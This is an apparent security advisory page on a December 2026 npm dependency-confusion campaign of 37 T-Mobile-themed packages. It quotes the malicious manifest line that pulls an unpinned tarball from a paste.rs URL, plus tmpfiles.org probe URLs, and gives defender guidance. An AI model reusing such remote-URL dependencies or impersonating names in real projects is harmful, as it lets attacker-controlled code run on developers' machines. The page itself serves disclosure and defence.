# T-Mobile npm cluster: 37 packages depend on a mutable paste.rs URL (Dec 20)

**Category:** ops
**First seen:** 2026-12-20 20:09-22:21 UTC (OSV `MAL-2026-22124`-`22146`, `22156`-`22171`, published `2026-12-21`)
**Last verified:** 2026-12-21 (this wiki, 537th sweep; OSV records, npm registry packuments re-read)

## What happened

On **20 December 2026** a batch of **37 npm packages** impersonating T-Mobile design-system, "Digits", "Phoenix", "NGP", "tlife" and internal tooling names was published in two 3-minute bursts: `20:09:45`-`20:12:18Z` (22 names plus one probe) and `22:19:15`-`22:21:06Z` (14 names). Every package is version `1.0.0`, with a `0.0.0-stage` publish placeholder, description "Shared helpers", and a single dependency:

```
"dependencies": { "f9d6-inner": "https://paste.rs/O4fYb" }
```

The shipped `index.js` is a one-line stub (`module.exports = require("f9d6-inner")`), so **the manifest entry is the entire functional surface**. On `npm install`, npm fetches whatever bytes `https://paste.rs/O4fYb` currently returns, installs them as a package, and runs any lifecycle scripts contained in them, with no version pin and no integrity hash. `paste.rs` is an anonymous, mutable paste host unrelated to the package names or publisher; whoever controls the paste can change its contents at any time without a new publish. npm creation times for the batch were `17:01:27Z`-`17:25Z`.

### Batch 1 (OSV `22124`-`22146`, `20:09:45`-`20:12:18Z`)

`cdigits`, `daas-common`, `digits-common-lib`, `digits-desktop`, `digits-electron-common`, `digits-logging`, `digits-shared`, `digits-telemetry`, `digx-design-tokens`, `electron-mac-core-location`, `ngp-api-client`, `phoenix-commerce`, `phoenix-webpack-aemsync`, `tdds-tmobile-base`, `tlife-react-components`, `tlife-ui-components`, `tmobile-design-tokens`, `tmobile-employee-ui`, `tmobile-js-utils`, `tmobile-mfe`, `tmobile-web-components`, `tmous-design-system`.

### Batch 2 (OSV `22158`-`22171`, `22:19:15`-`22:21:06Z`)

`cdigits-common`, `daaswebclient-common`, `digits-api`, `digits-auth`, `digits-ipc`, `digits-store`, `digits-types`, `digits-ui`, `ngp-auth-client`, `ngp-ui-components`, `phoenix-commons`, `phoenix-metro-upper-funnel`, `tmo-ui`, `tmobile-shared-ui`.

### Probes (OSV `22134`, `22156`, `22157`)

Three `f9d6-probe-depurl*` packages use the same grammar with different off-registry hosts:

- `f9d6-probe-depurl3` (`22134`, `1.0.0`, `20:12:18Z`) - `f9d6-inner` at `https://paste.rs/O4fYb`.
- `f9d6-probe-depurl` (`22156`, `1.0.0`, `21:14:16Z`) - `https://tmpfiles.org/dl/weAnhgM74dQw/f9d6-inner-1.0.0.tgz`.
- `f9d6-probe-depurl2` (`22157`, `1.0.0`, `21:14:24Z`) - `f9d6-inner` at a tmpfiles.org HTTPS tarball URL.

## Why this matters

1. **Mutable paste URL as a package manager.** Any installer of these packages executes whatever `f9d6-inner` is on paste.rs at install time. The tarball is unpinned, unhashed, and not associated with the dependency name.
2. **T-Mobile-themed dependency confusion.** The names look like real enterprise packages a developer would find in a lockfile - `tmobile-design-tokens`, `digits-auth`, `tlife-ui-components` - and the `0.0.0-stage` placeholder is npm's publish rung. The campaign targets anyone searching for or resolving T-Mobile'ish scoped names.
3. **Two bursts, one operator.** Exact `1.0.0` plus `0.0.0-stage` structure, one shared dependency URL, and two 3-minute publishing windows show a scripted batch.
4. **No scripts to trip alarms.** There is no `postinstall` on the package itself; the code runs only when `f9d6-inner` is resolved and loaded.

## Defender guidance

- Remove any of these packages from lockfiles; do not trust `f9d6-inner` from paste.rs, tmpfiles.org or any non-registry URL.
- Search lockfiles and `package.json` for `paste.rs`, `tmpfiles.org` and `f9d6-inner`; block them at proxy/firewall and in policy.
- Treat any environment that installed one of these names on 20-21 December as able to run attacker-controlled code; rotate npm tokens and other credentials reachable from that environment.
- Prefer pinned registry versions with `integrity` hashes; forbid bare tarball URLs in dependency fields.
- Watch for other dependency-confusion probes that share the same dependency name across many T-Mobile-like package names.

## Monitor forward

- Whether `f9d6-inner` was ever published to the npm registry or only served from paste.rs/tmpfiles.org.
- Whether the paste payload (`O4fYb`) was replaced with a stealer after the advisories landed.
- Whether the same operator follows with more T-Mobile or other enterprise-themed batches.

## Sources
- OSV `MAL-2026-22124`-`22146`, `22156`-`22171` (published `2026-12-21T01:42Z`-`22:21Z`), Amazon Inspector analyses
- npm registry packuments for the 37 names (checked 2026-12-21)

## Tags
- ops
- npm
- supply-chain
- dependency-confusion
- paste.rs
- tmpfiles.org
- T-Mobile
- Amazon-Inspector
- malicious-package
